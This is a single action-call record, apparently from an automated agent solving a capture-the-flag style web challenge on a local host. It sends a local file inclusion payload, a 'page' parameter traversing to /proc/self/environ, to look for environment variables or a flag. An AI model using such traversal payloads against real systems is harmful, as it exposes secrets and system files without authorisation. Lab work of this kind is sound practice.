# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 检查响应体是否包含环境变量或flag关键字","directly_call_identifier":"lfi_include_proc_self_environ","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"flag","method":"GET","query-params":"page=../../../../../../proc/self/environ","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32794/index.php"},"next_movements":[{"id":"lfi_include_access_log","op":"done"},{"id":"proc_self_environ_test","op":"doing"}]}
```

